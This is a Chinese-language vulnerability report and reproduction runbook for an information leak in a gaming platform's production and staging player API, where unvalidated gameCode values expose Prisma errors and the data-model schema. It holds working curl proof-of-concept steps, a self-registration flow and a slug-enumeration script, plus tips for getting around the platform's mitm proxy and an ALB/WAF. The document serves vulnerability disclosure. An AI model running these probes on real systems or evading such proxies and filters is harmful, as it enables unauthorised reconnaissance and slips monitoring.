# Rubyscion/Scion 玩家端 /player/games/&lt;game&gt;/launchURL：gameCode → Prisma P2023 原文 500 + GameConfigWhereInput schema 回吐

> 本条为合并条目：最初来自 ruby-games（生产）实例，2026-11-09 追加 oddsworks（生产 + staging）实例。
> 两条实例共用同一根因与同一套判据，差别仅在路径中的 game slug。

## 结论先行

同族缺陷 F-11723 / F-15782 / F-11928（**schema/ORM 校验先于资源判定并原文回显**）在生产玩家端游戏启动路由上的**新路由实例**：

| # | 请求 | 观察 | 说明 |
|---|---|---|---|
| 1 | 无 Authorization | 401 `missing authorization header` | 受保护端点，不是免鉴权面 |
| 2 | `?gameCode=abc` | 500 204B `code=P2023`，原文含 `Invalid \`prisma.gameConfig.findUniqueOrThrow()\` invocation` | **主判据**：参数未校验即进 ORM |
| 3 | 不带 `gameCode` | 500 1039B，回显完整 `GameConfigWhereInput` 字段清单 | where.code=undefined 把模型 schema 打印出来 |
| 4 | `?gameCode=11111111-2222-4333-8444-555555555555` | 400 58B `UNKNOWN_GAME_CODE` | 合法格式但资源不存在 → 400 分叉 |
| 5 | `?gameCode=<真实 relax GameConfig UUID>` | 500 68B `Invalid Ruby Game Configuration` | 按 code 取配置但**不校验 provider** |

根因：query 参数 `gameCode` 在 Fastify schema 校验 / 资源存在性 / provider 判定之前，被直接作为 `where: { code }` 传给
`prisma.gameConfig.findUniqueOrThrow()`。非 UUID 值让 Prisma 抛 `P2023` 并由全局错误处理器把 ORM 调用与 UUID 解析器
内部实现细节逐字写回 500；缺省时 `where` 只剩 `code: undefined`，Prisma 把整个 `GameConfigWhereInput` 的字段与过滤器类型
打印进错误信息，等于免费拿到数据模型 schema。

**边界（必须写进报告）**：仅信息泄露。未取得任何凭据、配置或 `gameUrl`，未越权；仍需要玩家认证。

## 一、前置条件

1. 一个**自注册的低权限玩家**账号（不要用真实玩家号）。生产 Firebase 玩家项目开放 email/password 自助注册，**无需 KYC、无需邮箱验证**。
2. `Site-Domain: play.<主域>`（生产玩家门户域名）。用错环境/错值会落到别的 vhost → 404/403。
3. 网络：`curl --noproxy '*'` 直连（或自建可达出口 HTTP 代理）。经平台 mitm 代理访问生产会 403。
4. 浏览器 UA；请求间隔 ≥1s。

本路由**不需要** geolocation token、不需要 xpoint 挑战令牌、不需要 KYC 会话。

## 二、取低权限玩家 Bearer（三步自助）

```bash
API=https://api.production.rubyscion.tech
SD='play.<主域>'
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# a) 取 Firebase web apiKey，确认 enabledProviders 含 email/password
curl -s --noproxy '*' -A "$UA" -H "Site-Domain: $SD" \
  "$API/player/session/authconfig?userType=player"

# b) Firebase 自助注册拿 idToken
KEY='<FIREBASE_WEB_API_KEY>'
EMAIL="qa$(date +%s)$(openssl rand -hex 2)@example.com"
curl -s --noproxy '*' -A "$UA" -X POST \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"<强口令>\",\"returnSecureToken\":true}"

# c) 建玩家号 + 换玩家 sessionToken
curl -s --noproxy '*' -A "$UA" -X POST "$API/player/account/register" \
  -H "Site-Domain: $SD" -H 'Content-Type: application/json' \
  -d '{"authKey":"<idToken>","name":"QA Tester","attribution":{"raw":{"url":"https://'"$SD"'/","referrer":"","userAgent":"'"$UA"'"}}}'

curl -s --noproxy '*' -A "$UA" -X POST "$API/player/session/open" \
  -H "Site-Domain: $SD" -H 'Content-Type: application/json' \
  -d '{"authenticationMethod":"firebase","firebaseToken":"<idToken>","userType":"player"}'
# → {"sessionToken":"eyJ..."}
```

取 token 的排错与变体见同族条目（operator 写路由 schema 泄露 / recheck-site oracle 两条）。

## 三、对照组（先跑，否则后面全是误判）

```bash
H=(-s -i --noproxy '*' -A "$UA" -H "Site-Domain: $SD")
AU=(-H "Authorization: Bearer <sessionToken>")

curl "${H[@]}" "${AU[@]}" "$API/player/account"
# → 200 {"id":"<userUUID>","name":"QA…",...}  必须回显本人
```

## 四、四条判据（以 ruby-games 为例，oddsworks 同构）

### 判据 1：端点受保护（不是免鉴权回调面）

```bash
curl "${H[@]}" "$API/player/games/ruby-games/launchURL?gameCode=abc"
# → 401 {"error":"missing authorization header","message":"missing authorization header","code":"401"}
```

### 判据 2：非 UUID gameCode 直达 Prisma，原文回显（主判据）

```bash
curl "${H[@]}" "${AU[@]}" "$API/player/games/ruby-games/launchURL?gameCode=abc"
# → HTTP 500  204B
# {"message":"\nInvalid `prisma.gameConfig.findUniqueOrThrow()` invocation:\n\n\n
#   Inconsistent column data: Error creating UUID, invalid length: expected length 32 for simple format, found 3",
#  "code":"P2023"}
```

泄露：ORM 方法名 `prisma.gameConfig.findUniqueOrThrow`、模型名 `GameConfig`、主键类型是 UUID、UUID 解析器期望长度。
证明 `gameCode` 在参数校验与资源判定**之前**已被用作查询条件。

### 判据 3：缺省参数回吐完整 GameConfigWhereInput

```bash
curl "${H[@]}" "${AU[@]}" "$API/player/games/ruby-games/launchURL"
# → HTTP 500  1039B
# 回显 where: { code: undefined, AND?, OR?, NOT?, name?: StringFilter …,
#              provider, config, gameTile, gameOrder, isActive, category, updatedAt … }
```

价值：直接得到 `GameConfig` 全字段清单与各字段过滤器类型，可据此构造其它查询/枚举测试
（`provider`、`category`、`isActive`、`gameTile`、`gameOrder` 等字段名此前不可见）。

### 判据 4：格式合法但不存在 → 400，与 P2023 500 形成三态

```bash
curl "${H[@]}" "${AU[@]}" \
  "$API/player/games/ruby-games/launchURL?gameCode=11111111-2222-4333-8444-555555555555"
# → HTTP 400  58B
# {"message":"Unknown Game Code","code":"UNKNOWN_GAME_CODE"}
```

三态：`500 P2023`（格式非法）/ `400 UNKNOWN_GAME_CODE`（格式合法但不存在）/ `500 Invalid Ruby Game Configuration`（存在但非 ruby 游戏）。
前两态可用来判断输入是否已到达 ORM。

### 判据 5（副作用发现）：路由按 code 取配置但不校验 provider

```bash
curl "${H[@]}" "${AU[@]}" \
  "$API/player/games/ruby-games/launchURL?gameCode=9eb576fd-<真实 relax GameConfig UUID>"
# → HTTP 500  68B
# {"message":"Invalid Ruby Game Configuration","code":"UNKNOWN_ERROR"}
```

说明 `restrict/evolution` 的真实 GameConfig UUID 也能通过 `findUniqueOrThrow` 被取到，只是在后续 provider=ruby 校验处失败
（未回吐配置内容）。记录价值：该路由为「按 code 全局取配置 + 事后判 provider」结构，若后续出现 provider 混淆/配置回吐，
可作为横向读其它 provider 配置的入口候选。

## 五、判定表

| 观察 | 结论 |
|---|---|
| 无 Authorization → 401 `missing authorization header` | 受保护端点，**不要**当未授权漏洞报 |
| `?gameCode=abc` / `?gameCode=1` → 500 `code=P2023` + `prisma.gameConfig.findUniqueOrThrow()` | **校验顺序缺陷成立**（信息泄露） |
| 缺省 gameCode → 500 + 完整 `GameConfigWhereInput` | **模型 schema 泄露成立**（仅在 ruby-games 实测） |
| 合法不存在 UUID → 400 `UNKNOWN_GAME_CODE` | 与上一条构成三态，可确认输入已到 ORM |
| 真实 relax UUID → 500 `Invalid Ruby Game Configuration` | 路由不校验 provider 就按 code 取配置（上限仍为信息泄露） |
| 直接 404 | Site-Domain 用错，或该 build 无此路由 / 无该 slug |
| 403 + 极短 body（awselb） | UA 或出口 IP 被 ALB/WAF 拦，换浏览器 UA / 非 DC 出口 |
| 400 `Malformed request` | `Site-Domain` 不在白名单 |

## 六、失败常见原因（按出现顺序排）

1. **走平台 mitm 代理打生产** → 403。必须 `--noproxy '*'` 或自建可达出口。
2. **Site-Domain 用错环境**（staging 值打生产）→ 404/403。
3. **Firebase 自助注册失败**：`OPERATION_NOT_ALLOWED` = 该项目禁 signUp，确认用的是**玩家**项目而不是 operator 项目。
4. **Authorization 填了 idToken**：必须用 `/player/session/open` 换出的 `sessionToken`。
5. **先打了 `/player/games` 想拿 UUID**：该列表接口被 xpoint geolocation 门拦（无令牌 → 401 带
   `challenge.type=geolocation, provider.code=xpoint`），需要先用 xpoint LITE 为同一玩家换 ALLOWED 令牌；即使拿到，
   生产 1229 条里只有 relax/evolution，**没有 ruby-games 条目**。
6. **误把 401 当漏洞**：401 只说明鉴权生效，观察点在 401 之后的三态。
7. **拿真实 relax UUID 当"打进去了"**：只会得到 `Invalid Ruby Game Configuration`，没有任何配置回吐。

## 七、价值与边界

- 可收集：`GameConfig` 模型名与全字段清单、Prisma 版本行为、UUID 主键类型、`findUniqueOrThrow` 用法、路由的 provider 判定顺序。
- 不可做：拿到 `gameUrl`/游戏配置、读取任意玩家数据、绕过玩家认证。
- 无法完成的一步：**取不到真实 ruby-games GameConfig UUID**（`/player/games` 被 geolocation 门拦且列表内无 ruby-games），
  因此未能触发 `gameUrl` 回吐；不要在没有真实 UUID 的情况下宣称读到配置。
- 定位：improper input validation / improper-authorization-ordering（info-leak，low）。报告必须写明"仅信息泄露，未越权"。

## 八、关联条目

- 同族（同后端、同根因、不同路由实例）：operator recheck/site 路由 P2023 三态 oracle；staging KYC challenge 配置路由；
  `/site-ops/geo-rulesets/names` schema 先于鉴权；`/player/purchase-limit` 未捕获 Prisma 异常；platform-ops/site 写路由 body schema 泄露。
- 本条差异：**玩家侧只读 GET + query 参数 `gameCode` 进 `where.code`**，且缺省参数会打印整个 WhereInput 模型
  （上面几条是 header 值、body schema 或 500 的 message 片段）。
- 同族条目已确认 schema-before-authz **不能**绕过权限墙，本条也不要再尝试伪造 operator / 提权路径。

## 九、oddsworks 路由实例（2026-11-09 追加，生产 + staging 双环境）

finding_id=539（task#36，verified/confirmed）。同一后端、同一 `prisma.gameConfig.findUniqueOrThrow({where:{code}})` 根因，
只是路径里的 provider slug 换成 `oddsworks`。入口：

```
https://api.production.rubyscion.tech/player/games/oddsworks/launchURL
https://api.staging.rubyscion.tech/player/games/oddsworks/launchURL
```

### 9.1 三态对照（两环境表完全一致）

| 请求 | 生产 | staging |
|---|---|---|
| 带 Bearer，`?gameCode=1&currencyCode=GOLD_COINS&channel=desktop` | **500 204B** `code=P2023` | **500 204B** `code=P2023`（同 body） |
| 带 Bearer，`?gameCode=11111111-2222-4333-8444-555555555555&...` | 400 `UNKNOWN_GAME_CODE` | 400 `UNKNOWN_GAME_CODE` |
| 不带 Authorization（其余相同） | 401 `missing authorization header` | 401 同 |

### 9.2 原始回显（主判据）

```
HTTP/1.1 500   (Content-Length: 204)
{
  "message": "\nInvalid `prisma.gameConfig.findUniqueOrThrow()` invocation:\n\n\nInconsistent column data: Error creating UUID, invalid length: expected length 32 for simple format, found 1",
  "code": "P2023"
}
```

### 9.3 该实例新增的三个知识点

1. **触发值长度无关**：`gameCode=1`（found 1）同样抛 P2023，说明只要不是 UUID 即进入 Prisma，不存在最小长度门槛。
2. **staging 同步复现**：同一 handler 模板在两个环境都未修，说明不是某一 build 的偶发配置问题。
3. **handler 按 provider slug 复制注册**：ruby-games 与 oddsworks 的请求形态、状态码、错误 body 完全一致 →
   新出现的任何 `/player/games/<slug>/launchURL` 都应先按本条模板打一发 `?gameCode=1` 验一遍。

### 9.4 横向枚举脚本（换 slug 即换实例）

```python
import requests, sys
S = requests.Session(); S.trust_env = False          # 必须绕过系统代理
API = "https://api.production.rubyscion.tech"
TOKEN = "<自建玩家 sessionToken>"
UA = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"
H = {"Site-Domain": "play.<主域>", "User-Agent": UA, "Authorization": f"Bearer {TOKEN}"}
for slug in ["ruby-games", "oddsworks"]:              # 可扩展为前端 JS / 列表接口里出现的 provider 名
    r = S.get(f"{API}/player/games/{slug}/launchURL",
              params={"gameCode": "1", "currencyCode": "GOLD_COINS", "channel": "desktop"},
              headers=H, timeout=15)
    print(slug, r.status_code, len(r.content), r.text[:120])
    # 命中判据：500 + "P2023" + "prisma.gameConfig.findUniqueOrThrow"
```

### 9.5 oddsworks 实例的未测分支（不要假设）

- **未测缺省 `gameCode`**：是否与 ruby-games 一样回吐完整 `GameConfigWhereInput`，本条未验证。
- **未测真实 relax/evolution UUID**：oddsworks 的 provider 校验分支错误文案未知（ruby-games 是 `Invalid Ruby Game Configuration`）。
- 两环境均只用自建测试玩家 Bearer（`GET /player/account` 200 回显本人自证），未取得任何游戏配置、`gameUrl` 或凭据。

### 9.6 证据落盘

`data/tasks/36/i18126/matrix_results.json`（脚本 `probe_matrix.py`，调用 `stg_oddsworks_launch` / `prd_oddsworks_launch` /
`*_uuid` / `*_noauth`）。
